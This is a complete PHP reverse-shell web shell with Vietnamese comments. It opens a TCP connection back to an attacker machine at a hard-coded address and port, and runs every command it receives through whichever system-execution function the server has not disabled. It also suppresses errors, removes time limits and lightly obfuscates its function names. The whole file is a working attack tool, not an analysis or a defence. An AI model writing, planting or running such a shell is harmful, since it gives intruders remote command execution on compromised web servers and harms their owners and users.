/*<?php /**/
// Web Shell Reverse TCP
@error_reporting(0);@set_time_limit(0);@ignore_user_abort(1);@ini_set('max_execution_time',0);
$dis=@ini_get('disable_functions');
if(!empty($dis)){
    $dis=preg_replace('/[, ]+/',',',$dis);
    $dis=explode(',',$dis);
    $dis=array_map('trim',$dis);
}else{
    $dis=array();
}

$ipaddr = '192.168.117.129'; //IP của máy tấn công
$port = 4444; //Port lắng nghe trên máy tấn công
// Hàm thực thi lệnh hệ thống
if(!function_exists('oJqPTSTbDoRw')){
    function oJqPTSTbDoRw($c){
        global $dis;

        if (FALSE!==stristr(PHP_OS,'win')){
            $c=$c." 2>&1\n";
        }
        $CuJVf='is_callable';
        $hmOa='in_array';
        
        if($CuJVf('passthru')&&!$hmOa('passthru',$dis)){
            ob_start();
            passthru($c);
            $o=ob_get_contents();
            ob_end_clean();
        }else
        if($CuJVf('shell_exec')&&!$hmOa('shell_exec',$dis)){
            $o=`$c`;
        }else
        if($CuJVf('exec')&&!$hmOa('exec',$dis)){
            $o=array();
            exec($c,$o);
            $o=join(chr(10),$o).chr(10);
        }else
        if($CuJVf('proc_open')&&!$hmOa('proc_open',$dis)){
            $handle=proc_open($c,array(array('pipe','r'),array('pipe','w'),array('pipe','w')),$pipes);
            $o=NULL;
            while(!feof($pipes[1])){
                $o.=fread($pipes[1],1024);
            }
            @proc_close($handle);
        }else
        if($CuJVf('popen')&&!$hmOa('popen',$dis)){
            $fp=popen($c,'r');
            $o=NULL;
            if(is_resource($fp)){
                while(!feof($fp)){
                    $o.=fread($fp,1024);
                }
            }
            @pclose($fp);
        }else
        if($CuJVf('system')&&!$hmOa('system',$dis)){
            ob_start();
            system($c);
            $o=ob_get_contents();
            ob_end_clean();
        }else
        {
            $o=0;
        }

        return $o;
    }
}
// Thiết lập kết nối ngược
$nofuncs='no exec functions';
if(is_callable('fsockopen') and !in_array('fsockopen',$dis)){
    $s=@fsockopen("tcp://$ipaddr",$port);
    if ($s === false) {
        error_log("fsockopen failed to connect to $ipaddr:$port");
        exit("Failed to connect to $ipaddr:$port");
    }// Gửi thông điệp xác nhận
    while($c=fread($s,2048)){
        $out = '';
        if(substr($c,0,3) == 'cd '){
            chdir(substr($c,3,-1));
        } else if (substr($c,0,4) == 'quit' || substr($c,0,4) == 'exit') {
            break;
        }else{
            $out=oJqPTSTbDoRw(substr($c,0,-1));
            if($out===false){
                fwrite($s,$nofuncs);
                break;
            }
        }
        fwrite($s,$out);
    }
    fclose($s);
}else{
    // Sử dụng socket nếu fsockopen không khả dụng
    $s=@socket_create(AF_INET,SOCK_STREAM,SOL_TCP);
    if ($s === false) {
        error_log("socket_create failed");
        exit("Failed to create socket");
    }// Kết nối đến máy tấn công
    if (@socket_connect($s,$ipaddr,$port) === false) {
        error_log("socket_connect failed to $ipaddr:$port");
        exit("Failed to connect socket to $ipaddr:$port");
    }
    // Gửi thông điệp xác nhận
    @socket_write($s,"socket_create");
    while($c=@socket_read($s,2048)){
        $out = '';
        if(substr($c,0,3) == 'cd '){
            chdir(substr($c,3,-1));
        } else if (substr($c,0,4) == 'quit' || substr($c,0,4) == 'exit') {
            break;
        }else{
            // Thực thi lệnh và lấy kết quả
            $out=oJqPTSTbDoRw(substr($c,0,-1));
            if($out===false){
                @socket_write($s,$nofuncs);
                break;
            }
        }
        @socket_write($s,$out,strlen($out));
    }
    @socket_close($s);
}